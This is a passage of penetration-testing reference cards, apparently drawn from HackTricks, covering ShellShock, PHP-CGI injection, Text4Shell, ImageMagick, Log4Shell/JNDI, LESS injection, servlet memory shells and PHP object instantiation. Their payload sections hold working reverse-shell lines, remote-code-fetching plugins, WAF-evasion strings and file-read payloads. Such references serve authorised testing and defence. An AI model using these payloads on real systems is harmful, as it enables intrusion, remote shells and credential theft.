- Metasploit: exploit/linux/http/beyondtrust_rs_mrs_file_upload (automates both guest sessions, worker discovery, env read, native transfer, extensionless PHP request)


## Notes
- CVE-2026-102764; research validated only on Remote Support 24.1.2 - other builds/releases not confirmed
- Chain strictly requires the public issue menu AND thin chat to be enabled
- msf check detects version only; does not confirm exploitability
- WritableDir overrides the native public directory if automatic environment discovery fails
- DownloadAnonymousFiles is named from the worker's perspective (worker receives); UploadFiles sends a file back out


## Related
- pentesting-web/file-upload (arbitrary-write-to-webroot chain)

---

<!-- card:cgi.md -->
### ▸ CGI Pentesting (ShellShock, PHP-CGI argument injection, httpoxy)
*source: `methodology/cards/vuln/cgi.md`*

# CGI Pentesting (ShellShock, PHP-CGI argument injection, httpoxy)

`network-services-pentesting/pentesting-web/cgi.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/cgi.md)

> CGI maps request data into environment variables and argv, enabling ShellShock env-var command injection, PHP-CGI argument injection to RCE/source disclosure, PATH_INFO abuse, centralized-dispatcher handler injection, and httpoxy outbound-proxy hijack.

## Fire when you see (fingerprints)
- /cgi-bin/, /cgi-sys/ directories; *.cgi, *.pl, *.sh, *.py extensions
- Old Apache + mod_cgi with a cgi folder
- Centralized CGI dispatcher endpoints e.g. /cgi-bin/cstecgi.cgi with topicurl=<handler> selector
- PHP reachable via CGI handler, especially XAMPP for Windows (CVE-2024-4577)
- PHP version <5.3.12 / <5.4.2 (CVE-2012-1823/2311) or pre-8.1.30/8.2.24/8.3.12
- Accessing .php with no query '=' returns odd behavior; /index.php?-s dumps source
- PHP 'Security Alert!' response on direct cgi/php invocation (cgi.force_redirect)
- App performs server-side outbound HTTP (update checks, webhooks, avatar fetch, SSO helpers)


## Detection
- nmap --script=http-shellshock --script-args uri=/cgi-bin/admin.cgi
- Reflected ShellShock: curl -H 'User-Agent: () { :; }; echo VULNERABLE' then grep response
- Blind ShellShock: sleep-based or ping/web callback with tcpdump monitoring
- nikto -C all tests every CGI directory
- PHP-CGI source canary: /index.php?-s reveals source code
- CVE-2024-4577 test: POST body <?php phpinfo();?> with ?%ADd+allow_url_include... and check for phpinfo render
- Quote-smuggling canary (CP437): /index.php?%A8-s%A8
- cgi.force_redirect test: compare direct call with and without 'Redirect-Status: 1' header (Security Alert! -> normal = signal)
- httpoxy: send 'Proxy: http://ATTACKER:8080' header, watch for outbound connection to your host
- Fuzz extra path data after script name to detect PATH_INFO handling differences


## Exploitation
- ShellShock via any header mapped to env var (User-Agent, Cookie, Referer): () { :;}; <cmd> -> bind/reverse shell
- Upload interpreter script into CGI-enabled dir with .cgi name + executable bit, request over HTTP
- PHP-CGI (CVE-2012-1823): /?-d allow_url_include=1 -d auto_prepend_file=php://input with PHP in request body = RCE
- Windows PHP-CGI (CVE-2024-4577): soft-hyphen %AD best-fit converts to '-' bypassing 2012-1823 fix
- Post-fix quote-smuggling (OEM code page e.g. 437): %A8 becomes '"' recreating -s option
- cgi.force_redirect bypass: attacker Redirect-Status header -> HTTP_REDIRECT_STATUS satisfies redirect check -> possible file inclusion via controlled SCRIPT_FILENAME
- PATH_INFO abuse: extra path used as router/file-selector/shell-concat (dot segments, encoded slashes, ;id)
- Centralized dispatcher: argv option injection (param=-n), parameter-to-shell (;id;), validator bypass -> arbitrary file write
- httpoxy: HTTP_PROXY env collision reroutes app/library outbound requests through attacker proxy -> steal internal traffic/credentials/tokens


## Escalation
- ShellShock echo-reflection -> blind sleep -> reverse shell -> metasploit multi/http/apache_mod_cgi_bash_env_exec
- PHP source disclosure (?-s) -> full RCE via auto_prepend_file=php://input
- httpoxy outbound hijack -> steal internal HTTP credentials/tokens, redirect internal subrequests (SSRF-like)
- Dispatcher validator bypass -> write /etc/init.d/S99rc for persistence/boot execution


## Bypasses
- %AD soft-hyphen best-fit conversion bypasses CVE-2012-1823 '-' protection on Windows (code pages 932/936/950)
- %A8 quote smuggling on OEM-ACP code page 437 bypasses the soft-hyphen fix
- Redirect-Status request header bypasses cgi.force_redirect gate
- Weak dispatcher validators often miss leading hyphen '-' for argv injection
- Unsetting $_SERVER['HTTP_PROXY'] insufficient if lib reads getenv('HTTP_PROXY')


## Payloads
```
User-Agent: () { :; }; echo "VULNERABLE TO SHELLSHOCK"
Cookie: () { :;}; /bin/bash -i >& /dev/tcp/10.10.10.10/4242 0>&1
curl --data-binary "<?php system('cat /flag.txt') ?>" "http://t/?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input"
http://target/test.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input (CVE-2024-4577)
http://target/index.php?%A8-s%A8
topicurl=setEasyMeshAgentCfg&agentName=;id;
Proxy: http://ATTACKER:8080
```


## Tools
- nmap http-shellshock
- nikto -C all
- shellshocker.py (liamim/shellshocker)
- metasploit multi/http/apache_mod_cgi_bash_env_exec
- curl
- Burp Hackvertor (urlencode)


## Notes
- CGI is an interface not a language; server config (not filename) decides execution
- CVE-2012-1823/2311 require accessing PHP file without a conventional '=' query param
- Complete PHP fix baselines: 8.1.30, 8.2.24, 8.3.12 (first fixes 8.1.29/8.2.20/8.3.8 were bypassed)
- httpoxy historically hit CGI PHP, Python CGI, Go net/http/cgi
- CVE-2014-6271 (ShellShock) + related Bash env-var function-definition flaws


## Related
- apache.md
- 9000-pentesting-fastcgi.md
- command-injection.md

---

<!-- card:commons-text-string-interpolation.md -->
### ▸ Apache Commons Text String Interpolation Injection (Text4Shell)
*source: `methodology/cards/vuln/commons-text-string-interpolation.md`*

# Apache Commons Text String Interpolation Injection (Text4Shell)

`pentesting-web/commons-text-string-interpolation.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/commons-text-string-interpolation.md)

> User input reaching Commons Text StringSubstitutor.createInterpolator().replace() lets an attacker pick a StringLookup prefix, enabling DNS/HTTP exfil and (via script lookup) code execution — CVE-2022-42889 Text4Shell.

## Fire when you see (fingerprints)
- Java app using Apache Commons Text StringSubstitutor / createInterpolator()
- Commons Text versions 1.5 to 1.9 (dangerous lookups default-on)
- User input reflected/processed through an interpolator .replace(...)
- ${prefix:name} style interpolation accepted in input
- Even patched 1.10.0+ if StringLookupFactory.defaultStringLookups system property re-enables lookups


## Detection
- Send ${dns:address|UNIQ.oast-domain} and watch for a DNS hit carrying your label
- Send ${url:UTF-8:http://UNIQ.oast-domain/} and watch for an HTTP hit
- Send ${script:javascript:3 + 4} and look for 7 reflected back (proves script evaluation)
- A DNS or HTTP callback with your label proves the lookup ran


## Exploitation
- Choose a dangerous lookup prefix: script (ScriptEngineName:Script), url (CharsetName:URL), or dns (address|host)
- Script lookup via Nashorn javascript engine → expression / code execution
- url lookup → SSRF / outbound HTTP; dns lookup → DNS exfil oracle
- Default-on lookups env/sys/file still disclose data: ${env:PATH}, ${file:UTF-8:/etc/hostname}


## Escalation
- script lookup escalates from data disclosure to code execution (full Text4Shell RCE)
- url lookup → SSRF reaching internal services
- Chain file/env/sys lookups to read config, environment, and local files


## Bypasses
- Patched version (1.10.0+) is NOT proof lookups are off — defaultStringLookups system property can re-enable them


## Payloads
```
${dns:address|<uniq>.<oast-domain>}
${url:UTF-8:http://<uniq>.<oast-domain>/}
${script:javascript:3 + 4}
${env:PATH}
${file:UTF-8:/etc/hostname}
```


## Tools
- OAST/Burp Collaborator or interactsh (DNS/HTTP callback)


## Notes
- Nashorn (javascript engine) was removed in JDK 15 (JEP 372), so script lookup needs another script engine on newer JDKs even when dns/url still work
- Same ${prefix:name} expansion mechanic as Log4Shell but a distinct library
- 1.5-1.9 enabled script/url/dns by default (CVE-2022-42889); 1.10.0 disabled them


## Related
- Log4Shell / Log4j JNDI injection
- SSTI
- SSRF
- Java expression language injection

---

<!-- card:imagemagick-security.md -->
### ▸ ImageMagick Security
*source: `methodology/cards/vuln/imagemagick-security.md`*

# ImageMagick Security

`network-services-pentesting/pentesting-web/imagemagick-security.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/imagemagick-security.md)

> ImageMagick behind upload/thumbnail/conversion pipelines can be driven from a single crafted SVG/PNG/PDF to arbitrary file read, arbitrary file write and RCE by abusing weak policy.xml, MVG/MSL coders and the Ghostscript delegate.

## Fire when you see (fingerprints)
- Image upload / avatar / thumbnail / document-conversion / CI-CD pipeline accepting user images
- Backend calls magick / convert / mogrify / identify or a language binding
- Accepts SVG, EPS, PS, PDF, MSL, or MSVG inputs
- ImageMagick version strings (e.g. 7.1.0-49, 7.1.1-35) / AppImage builds
- Ghostscript delegate present (gs in delegates.xml)
- policy.xml present but denylist-style or missing coder restrictions
- Processed/resized copy of an uploaded image is downloadable


## Detection
- magick -list policy ; identify -list format | grep -E 'SVG|MSL|PS|EPS|PDF' ; convert -list delegate | grep -iE 'gs|ghostscript' ; find / -iname policy.xml
- Black-box CVE-2022-44268: upload pngcrush-crafted PNG with tEXt profile pointing at a file, download processed copy, identify -verbose for a 'Raw profile type' hex blob
- Confirm active policy.xml, mime.xml, delegate.xml on the target build — a PS deny rule alone is insufficient if the PDF coder + delegate remain reachable
- For AppImage CVE-2024-41817, inspect packaging/AppRun search paths and privileged execution without invoking magick from an untrusted CWD


## Exploitation
- SVG -> MVG line injection: XML-encoded CR (
) in <polyline points="..."> becomes a new MVG line
- MVG 'image Over X,Y W,H URL' primitive loads internal coders/handlers (data:, msl:) not just HTTP
- msl: execution: run Magick Scripting Language from disk → arbitrary file write (<read>/<write> filenames)
- Ghostscript delegate as file dropper (even for SVG, via embedded data:image/x-eps;base64,...): .tempfile + writestring + renamefile under SAFER to drop /tmp/payload.msl, then load msl:/tmp/payload.msl
- PNG tEXt chunk with keyword 'profile' treated as a filename → file content attached as raw profile, kept in output → arbitrary file read (CVE-2022-44268)
- PDF filename routing: a .pdf suffix selects the PDF coder whose Ghostscript delegate interprets PostScript not starting with %PDF- even if PS coder is denied
- MSL label:@ read: <read filename="label:@/etc/passwd"/> renders a file into an output image
- CVE-2020-29599: SVG/MSL reaching PDF delegate supplies unsafe -authenticate value → shell command injection
- Classic ImageTragick delegate shell-metacharacter injection


## Escalation
- Arbitrary file write into web root / cron path / shell init / authorized_keys → RCE or persistence
- Arbitrary file read of /etc/passwd, config/secret files with ImageMagick process permissions
- Local privilege escalation via AppImage empty LD_LIBRARY_PATH/MAGICK_CONFIGURE_PATH entry loading libs/config from attacker-writable CWD (CVE-2024-41817)
- DoS: profile value '-' makes ImageMagick read from stdin and hang (CVE-2022-44267)
- Scheduled mogrify/convert over a lower-privileged writable upload dir runs attacker files under the helper's identity


## Bypasses
- PS/EPS deny rule bypassed because reachable PDF coder forwards to Ghostscript delegate
- Coder policy patterns are case-sensitive — lowercase coder names leave permissions unintentionally open
- Denylist policies bypassed by new coder/payload variants — allowlist needed
- Validate-then-reopen TOCTOU: validate bytes, then atomic-rename replacement .msvg forces internal MSVG parser (not librsvg) before reopen-by-pathname
- JXL-like signature with 0x25 (%) size byte makes codestream lines PostScript comments, satisfying image-type checks while .pdf routes to Ghostscript


## Payloads
```
<polyline points="0,0 50,50
image Over 0,0 1,1 'msl:/tmp/payload.msl'
100,0"/>
image Over X,Y W,H 'URL'
<image><read filename="xc:red[10x10]"/><write filename="png:/var/www/html/poc.png"/></image>
<image><read filename="label:@/etc/passwd"/><write filename="/tmp/output.png"/></image>
data:image/x-eps;base64,...  (embedded EPS loaded via injected MVG)
pngcrush -text a "profile" "/etc/hosts" input.png  then  convert pngout.png processed.png  then  identify -verbose processed.png
Hardening: <policy domain="coder" rights="none" pattern="{SVG,EPS,PS,MSL}" />
```


## Tools
- magick / convert / mogrify / identify (-list policy, -verbose)
- pngcrush (-text a "profile" "/etc/hosts" input.png)
- exiv2 (-pS to list tEXt chunk)
- ImageMagick Security Policy Evaluator (doyensec hosted tool)
- ImagePanick PoC / Docker lab (e1abrador)
- CVE-2022-44268 PoC (duc-nt)
- Sandboxes: nsjail, firejail, container, librsvg


## Notes
- An absent raw profile in the processed image does NOT rule out CVE-2022-44268 (different path / no file access / metadata stripped).
- Do not invoke magick merely to check its version from an untrusted CWD — execution is the dangerous step (AppImage CVE).
- The MSVG race is a post-validation file-read/write primitive, not a Ghostscript sandbox escape; it needs the app to reopen the same attacker-influenced pathname.
- Prefer allowlist policy, upper-cased coder names, disabled Ghostscript delegate, dedicated librsvg, and sandboxed conversion.


## Related
- formula-csv-doc-latex-ghostscript-injection.md
- pentesting-web/file-upload/
- pentesting-web/race-condition.md
- CVE-2024-41817
- CVE-2020-29599
- CVE-2022-44268
- CVE-2022-44267

---

<!-- card:java-servlet-filter-memory-shells.md -->
### ▸ Java Servlet-Filter Memory Shells
*source: `methodology/cards/vuln/java-servlet-filter-memory-shells.md`*

# Java Servlet-Filter Memory Shells

`network-services-pentesting/pentesting-web/java-servlet-filter-memory-shells.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/java-servlet-filter-memory-shells.md)

> A post-exploitation technique: register an attacker-controlled Servlet Filter in-memory so its doFilter inspects a chosen header and serves shell traffic, with no JSP/WAR dropped to disk.

## Fire when you see (fingerprints)
- Java web app running in Tomcat or Jetty servlet container
- Existing code-load/registration primitive already achieved (filter is NOT initial access)
- Jetty/Tomcat filter chain present (javax.servlet.Filter on Tomcat<=9, jakarta.servlet.Filter on Tomcat>=10)
- PaperCut MF (CVE-2026-82078 / CVE-2026-81578) reported context
- Requests triggering behaviour based on a specific/magic HTTP header value rather than a URL path
- Fileless web shell with no JSP/WAR artifact on disk


## Detection
- Look for a filter registered at the START of the filter chain that it did not ship with
- Behaviour keyed on a chosen request header seen before later filters/app resources run
- Loaded in-memory class with no corresponding on-disk .class/.jsp (loader + .bin chunks may already be deleted)


## Exploitation
- Requires an existing way to load/register attacker code in the running app; the filter itself is persistence/execution, not a bypass
- doFilter inspects a chosen header; matching requests get shell handling, others pass down the chain via chain.doFilter
- Place the filter before other filters so it sees requests before later filters and app resources
- Register at the start of a Jetty (or Tomcat) filter chain — as the in-memory second stage did in the PaperCut case


## Escalation
- Staged class loading: first-stage filter assembles a second class from numbered .bin chunks
- Pass assembled bytes to MethodHandles.lookup().defineClass(bytes)
- Call Class.forName() to initialize the defined class and run its static initializer (defineClass alone does NOT initialize)
- Deleting loader + chunks after init does not remove the already-loaded in-memory stage (forensic-resistant persistence)


## Bypasses
- Fileless: no JSP/WAR on disk to find
- Cleans up loader and .bin chunks post-init while the live in-memory stage survives


## Payloads
```
MethodHandles.lookup().defineClass(bytes) then Class.forName(name) to trigger static initializer
```


## Tools
- MethodHandles.Lookup.defineClass
- Class.forName


## Notes
- defined class must be in the lookup class's package; lookup must have package access; bytecode must match the running JVM
- Servlet API namespace must match container: Tomcat<=9 / older Jetty = javax.servlet.Filter; Tomcat>=10 = jakarta.servlet.Filter; wrong-namespace class will not implement the expected interface unless converted
- Not an initial-access bypass — depends on a prior code-load primitive


## Related
- JSP/WAR web shells
- Java deserialization RCE (as the loading primitive)
- PaperCut MF CVE-2026-82078 / CVE-2026-81578

---

<!-- card:jndi-java-naming-and-directory-interface-and-log4shell.md -->
### ▸ JNDI Injection & Log4Shell
*source: `methodology/cards/vuln/jndi-java-naming-and-directory-interface-and-log4shell.md`*

# JNDI Injection & Log4Shell

`pentesting-web/deserialization/jndi-java-naming-and-directory-interface-and-log4shell.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/jndi-java-naming-and-directory-interface-and-log4shell.md)

> Attacker-controlled JNDI lookups (classically via Log4j ${jndi:...} string substitution) point a Java app at a malicious LDAP/RMI/DNS server, which on vulnerable JDK/Log4j combos leads to remote class loading, deserialization, and RCE.

## Fire when you see (fingerprints)
- Java backend (servlet/Spring/Tomcat, .jar/.war, Java stack traces)
- log4j-core JAR present (find / -name 'log4j-core*.jar'), versions 2.0-beta9 to 2.14.1 for CVE-2021-44228
- User-controlled data reaching logged fields: HTTP headers (User-Agent, X-Api-Version, X-Forwarded-For, Referer), form fields, JSON body (e.g. Graylog POST /api/system/sessions username)
- Outbound DNS/LDAP callback fired after injecting ${jndi:ldap://...}
- Apps that call ctx.lookup() on attacker-influenced name; LDAP URLs like ldap://host/x, rmi://host/x, iiop://host/x
- Graylog: non-GET API needs X-Requested-By header
- Apache Commons Text StringSubstitutor (interpolation independent of Log4j)


## Detection
- Inject OOB payload into every reflected/logged field and watch for DNS/LDAP hit: ${jndi:ldap://x.burpcollaborator.net}, canarytokens, interactsh, dnslog.cn, log4shell.huntress.com
- Embed env/sysprops into the callback hostname to confirm AND exfil: ${jndi:ldap://jv-${sys:java.version}-hn-${hostName}.oob/a}
- Local version scan: find / -name 'log4j-core*.jar' | grep -E 'log4j-core-(1\.[^0]|2\.[0-9][^0-9]|2\.1[0-6])'
- Automated scanners: log4j-scan (fullhunt), Log4j-RCE-Scanner, silentsignal burp-log4shell, cisagov/log4j-scanner, Qualys log4jscanwin, logpresso scanner, palantir/log4j-sniffer
- A received DNS/LDAP callback proves the lookup ran, NOT that object reconstruction or command execution followed — must still exploit


## Exploitation
- Remote factory class via LDAP/RMI referral: marshalsec LDAPRefServer redirects to HTTP server hosting Exploit.class with code in static{} block; payload ${jndi:ldap://IP:1389/Exploit}
- JNDIExploit / JNDI-Exploit-Kit / JNDI-Injection-Exploit-Plus: auto-serve exploits — ldap://host:1389/Basic/Command/Base64/<b64cmd>, /Basic/ReverseShell/<ip>/<port>, /Basic/Dnslog/<domain>
- LDAP serialized-object route: javaSerializedData reconstructed if com.sun.jndi.ldap.object.trustSerialData=true + compatible local gadget on classpath
- ysoserial / ysoserial-modified generate gadget .ser (e.g. CommonsCollections5) served via JNDI-Exploit-Kit -P /tmp/cc5.ser for apps that only trust classpath gadget classes
- Local ObjectFactory reference: a factory class already on classpath selected via JNDI Reference (subject to factory filters)
- Post-Log4Shell (2.15+): message lookups removed, JNDI disabled by default; only exploitable where recursive config lookups are enabled (e.g. ${sys:cmd} in PatternLayout)


## Escalation
- Lookup-only (DNS callback) -> env/secret exfiltration via ${env:AWS_SECRET_ACCESS_KEY}, ${env:AWS_SESSION_TOKEN}, ${env:HOSTNAME}, ${sys:user.dir} etc. in callback hostname
- Exfil via exceptions: ${java:${env:FLAG}} forces unknown-lookup exception printed to stdout/stderr revealing value
- Blind char-by-char exfil via %replace conversion pattern: regex-match triggers exception (binary search) or ReDoS/amplification timeout (time-based) e.g. %replace{${env:FLAG}}{^CTF.*}{${error}}
- Lookup -> full RCE only after reaching an enabled object-reconstruction path + matching gadget on vulnerable JDK
- Recovered app credential becomes privilege escalation only if a higher-priv account separately accepts it


## Bypasses
- 2.15 localhost check bypass: ${jndi:ldap://127.0.0.1#evil.com/a}
- WAF obfuscation: ${${lower:j}ndi:...}, ${${upper:j}ndi:...}, ${${::-j}${::-n}${::-d}${::-i}:...}, ${${env:FOO:-j}ndi...}, unicode dotless-i ${lower:${upper:ı}}
- Alternate transports to dodge ldap filters: ${jndi:rmi://host/}, ${jndi:dns://host/}
- Graylog CSRF: must send X-Requested-By header (e.g. 'cli') or request never reaches vulnerable path


## Payloads
```
${jndi:ldap://attacker/a}
${jndi:ldap://127.0.0.1#attacker.com/a}
${${lower:j}ndi:${lower:l}${lower:d}a${lower:p}://attacker/}
${jndi:rmi://attacker/}
${jndi:ldap://IP:1389/Basic/Command/Base64/dG91Y2ggL3RtcC9wd25lZAo=}
${jndi:ldap://IP:1389/Basic/ReverseShell/IP/4444}
curl 127.0.0.1:8080 -H 'X-Api-Version: ${jndi:ldap://IP:1389/Exploit}'
${java:${env:FLAG}}
%replace{${env:FLAG}}{^(?=CTF)((.*)*)*salt$}{asd}
```


## Tools
- marshalsec (LDAPRefServer)
- JNDIExploit (feihong-cs, archived)
- JNDI-Exploit-Kit (pimps)
- JNDI-Injection-Exploit-Plus (cckuailong)
- ysoserial / ysoserial-modified
- log4j-scan, Log4j-RCE-Scanner, silentsignal burp-log4shell, cisagov/log4j-scanner, Qualys log4jscanwin, logpresso scanner, palantir/log4j-sniffer, local-log4j-vuln-scanner
- canarytokens, interactsh, dnslog.cn, Burp Collaborator, log4shell.huntress.com
- jcmd (VM.version, VM.system_properties) for runtime JVM inspection


## Notes
- CVE-2021-44228 (Critical RCE, 2.0-beta9..2.14.1); CVE-2021-45046 (incomplete 2.15 fix, DoS/bypass); CVE-2021-45105 (2.16 DoS); CVE-2021-44832 (2.17 JDBCAppender, needs config control); CVE-2021-4104 (log4j 1.x JMSAppender); CVE-2021-42550 (Logback)
- Modern JDK hardening: RMI useCodebaseOnly=true default since 7u21; LDAP trustURLCodebase=false default since 6u141/7u131/8u121; trustSerialData=false default in JDK21 / 8u461; JDK24 removed remote-code-download switches entirely; JDK17 added provider-specific factory filters
- Classify the target runtime BEFORE choosing a payload — a JAR filename or a local listener alone proves nothing about defaults
- 2.16+ removes message lookups and disables JNDI by default; config lookups still work and only expand recursively in config


## Diagrams to review (not in text)
- `../../images/image (275).png` — LDAP deserialization exploit flow screenshot — look for how a serialized Java object in the LDAP response is reconstructed; text restates it only partially
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (275).png
- `../../images/image (1059).png` — JNDI Reference (JavaFactory) exploit screenshot — look for the LDAP entry attributes (javaClassName/javaFactory/javaCodeBase) used to serve the factory class
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1059).png


## Related
- basic-java-deserialization-objectinputstream-readobject.md
- commons-text-string-interpolation.md
- regular-expression-denial-of-service-redos.md

---

<!-- card:less-code-injection.md -->
### ▸ LESS Code Injection (LFR, SSRF & RCE)
*source: `methodology/cards/vuln/less-code-injection.md`*

# LESS Code Injection (LFR, SSRF & RCE)

`pentesting-web/xs-search/css-injection/less-code-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xs-search/css-injection/less-code-injection.md)

> When user input is concatenated into a string parsed by a LESS compiler, injected @import (inline) directives read local files, perform SSRF (incl. cloud metadata), and via @plugin or inline backtick JS escalate to server-side RCE.

## Fire when you see (fingerprints)
- Parameter directly embedded into a stylesheet string parsed by a LESS engine (e.g. ?param= reflected into CSS)
- LESS preprocessor in use (Less.js / Node, less.php)
- SugarCRM endpoint /rest/v10/css/preview?param= (SA-2024-059 / CVE-2024-58258)
- Verbose app errors exposing parse failures with fields like extract (offending + adjacent lines)


## Detection
- Identify a param embedded inside a LESS-processed stylesheet string
- Inject ; to terminate the previous declaration and } to close the current block, then add directives
- Bracket imports with data: URI markers (@@START@@ / @@END@@) to carve fetched content out of compiled CSS output
- Start with an attacker callback URL to confirm import resolves server-side; then test loopback/private addresses and harmless readable files
- Record status, body, timing and structured error fields — blocked inline response may still be blind SSRF; rejected plain import may leak file content in parser diagnostics (extract)
- Backtick JS probe failing only proves inline JS disabled — does not rule out @plugin or dangerous imports


## Exploitation
- @import (inline) '<URL>' copies the imported resource into CSS output unprocessed → read local files (absolute path, traversal, or file:// if compiler accepts) and remote/internal resources (SSRF)
- Node.js Less: (inline) accepts normal absolute/relative filesystem paths (file:// not required); if inline is filtered, a plain @import still forces the compiler to parse the target as Less, leaking it via verbose parse errors
- SSRF to cloud metadata: @import (inline) "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
- RCE via @plugin: @plugin "https://attacker/less-plugin.js" — Node plugin loader evaluates JS source via CommonJS require; remote file's top-level code and install() run during compilation
- Legacy inline JavaScript (Less < 3.0.0 or javascriptEnabled:true / lessc --js): backtick JS expression executes during compile


## Escalation
- Local file read / LFI → SSRF (internal + cloud metadata/IAM creds) → server-side JavaScript RCE via @plugin or inline backtick JS
- Safe authorized probe: make the plugin do an out-of-band DNS/HTTP callback instead of a destructive command


## Bypasses
- If (inline) option is filtered, a plain @import still parses the file and verbose errors disclose contents
- Test local vs HTTP(S) plugin/import locations separately — configured file managers decide which schemes are supported; disabling plugins does NOT disable @import


## Payloads
```
1; @import (inline) 'data:text/plain,@@START@@'; @import (inline) '/etc/passwd'; @import (inline) 'data:text/plain,@@END@@'; //
@import (inline) "../../../../../../etc/passwd";
@import "../../../../../../etc/sysctl.conf"; // inspect full parse error
1; @import (inline) "http://169.254.169.254/latest/meta-data/iam/security-credentials/";
@plugin "https://attacker.example/less-plugin.js"; with module.exports={install(){require("child_process").execSync("id > /tmp/less-rce")}}
@out: `global.process.getBuiltinModule("child_process").execSync("id").toString()`; .probe { result: "@{out}"; }
SugarCRM PoC: GET {TARGET}rest/v10/css/preview?baseUrl=1¶m=<urlencoded-LESS>
```


## Tools
- Less.js (Node) / lessc
- less.php
- curl + python3 urllib.parse.quote (PoC script)


## Notes
- Real-world case: SugarCRM (ranges in SA-2024-059) /rest/v10/css/preview?param= → unauthenticated SSRF + local file read (KIS-2025-04, CVE-2024-58258); do not reduce to a blanket ≤14.0.0 claim
- Hardening: javascriptEnabled:false, disablePluginRule:true (lessc --disable-plugin-rule), custom file manager resolving traversal/symlinks/redirects, deny private/link-local + non-needed schemes, sandbox compiler


## Related
- CSS injection / XS-Search
- SSRF (cloud metadata/IAM)
- LFI / local file read
- CSS preprocessor injection

---

<!-- card:php-rce-abusing-object-creation-new-usd_get-a-usd_get-b.md -->
### ▸ PHP RCE via Arbitrary Object Instantiation (new $a($b))
*source: `methodology/cards/vuln/php-rce-abusing-object-creation-new-usd_get-a-usd_get-b.md`*

# PHP RCE via Arbitrary Object Instantiation (new $a($b))

`network-services-pentesting/pentesting-web/php-tricks-esp/php-rce-abusing-object-creation-new-usd_get-a-usd_get-b.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/php-tricks-esp/php-rce-abusing-object-creation-new-usd_get-a-usd_get-b.md)

> When attacker-controlled input reaches a PHP object-instantiation sink like new $_GET['a']($_GET['b']), class name and constructor args can be abused to reach SSRF, file write, XXE or full RCE via custom, autoloaded or built-in classes.

## Fire when you see (fingerprints)
- Source pattern new $var($arg) where $var/$arg derive from GET/POST/JSON
- Fatal error echoing a resolved class/format string on new $_GET['model']()
- Yii/Craft CMS config arrays reaching a constructor or Yii::createObject() sink
- JSON config bodies containing 'as <name>', 'class', '__class', '__construct()' keys
- Craft CMS build vulnerable to CVE-2025-32432
- Yii 2 build before 2.0.52
- Imagick extension present in dependency analysis
- PHP 7.0.0 specifically (Bug #71105 format-string in class-name resolution)


## Detection
- Grep source for new $<var>( with a user-tainted variable as class name or first arg
- Enumerate declared classes with get_declared_classes(); use reflection API to find constructors with interesting side effects (https://3v4l.org/2JEGF)
- For Yii: send minimal 'as session' behavior-attach JSON and check if phpinfo/callable fires on object close/destroy
- For format-string bug: curl '?model=%p-%p-%p' and inspect the Fatal error for leaked pointers (PHP 7.0.0 only)
- For 500-after-exec cases, confirm via OOB side channel (ping/DNS/HTTP callback) rather than response body


## Exploitation
- Custom class: set class name to a class whose __construct() calls system() (e.g. App), pass command as constructor arg
- Autoloading abuse: spl_autoload_register/__autoload include class_name + '.php' allowing path-controlled file include (version-dependent)
- Built-in class SplFileObject('http://attacker/') for SSRF; phar:// metadata deserialization pre-PHP 8.0 for object injection
- PDO DSN constructor new PDO('sqlite:/tmp/test.txt') for file creation/DB interaction
- SoapClient/SimpleXMLElement XXE on PHP <=5.3.22 / <=5.4.12 (libxml2 dependent)
- Imagick VID parser arbitrary file write (drop PHP shell in webroot); VID+msl protocol moves uploaded /tmp/phpXXXXXX temp file to chosen path
- Yii behavior-attach: 'as <name>' makes nested arrays object configs; '__class' overrides validated 'class' in Yii<2.0.52
- yii\rbac\PhpManager itemFile gadget evaluates any readable attacker-influenced PHP file as code
- PHP 7.0.0 format-string: %p leaks, width specifiers set byte count, %n writes to GOT (e.g. free) to partial-overwrite to system


## Escalation
- SSRF primitive (SplFileObject/http) -> phar:// deserialization -> object injection -> RCE pre-8.0
- Arbitrary file write (Imagick VID / PDO sqlite) -> webshell in web-accessible dir -> RCE
- Pre-auth redirect/session poisoning: inject <?=system($_GET['cmd'])?> into file-backed session, then load it via PhpManager itemFile gadget for RCE
- Format-string %n GOT overwrite of free->system, then trigger with class name containing shell pipe -> system('id')


## Bypasses
- Yii __class precedence over validated class bypasses class-only allowlists (pre-2.0.52)
- Legacy same-name constructor (App2) works pre-PHP7 but not PHP8
- Autoload behavior differences across PHP versions give alternate RCE routes when no custom classes reachable


## Payloads
```
new $a($b) with a=App, b=uname -a
new SplFileObject('http://attacker.com/')
new PDO('sqlite:/tmp/test.txt')
{"as session":{"class":"safe\\ExpectedBehavior","__class":"GuzzleHttp\\Psr7\\FnStream","__construct()":[[]],"_fn_close":"phpinfo"}}
{"as exploit":{"__class":"yii\\rbac\\PhpManager","__construct()":[{"itemFile":"/var/lib/php/sessions/sess_<PHPSESSID>"}]}}
curl "http://host/index.php?model=%p-%p-%p"  (PHP 7.0.0 Bug #71105)
```


## Tools
- reflection API / get_declared_classes()
- 3v4l.org (constructor behavior testing)
- Burp Collaborator / Interactsh / DNS for blind confirmation
- objdump/readelf (for format-string GOT targeting)


## Notes
- Summary of PT Swarm 'Exploiting Arbitrary Object Instantiations in PHP without Custom Classes'
- phar auto-metadata-unserialize removed in PHP 8.0; needs explicit Phar::getMetadata() or other gadget after
- Format-string bug is PHP 7.0.0 only, fixed in later 7.0.x
- Session-reuse: must trigger PhpManager with the SAME session ID that was poisoned


## Related
- PHP deserialization + autoload classes
- Phar deserialization
- Craft CMS CVE-2025-32432
- Yii 2.0.52 advisory

---

<!-- card:rce-with-postgresql-extensions.md -->
### ▸ PostgreSQL RCE via C Extensions / UDF
*source: `methodology/cards/vuln/rce-with-postgresql-extensions.md`*

# PostgreSQL RCE via C Extensions / UDF

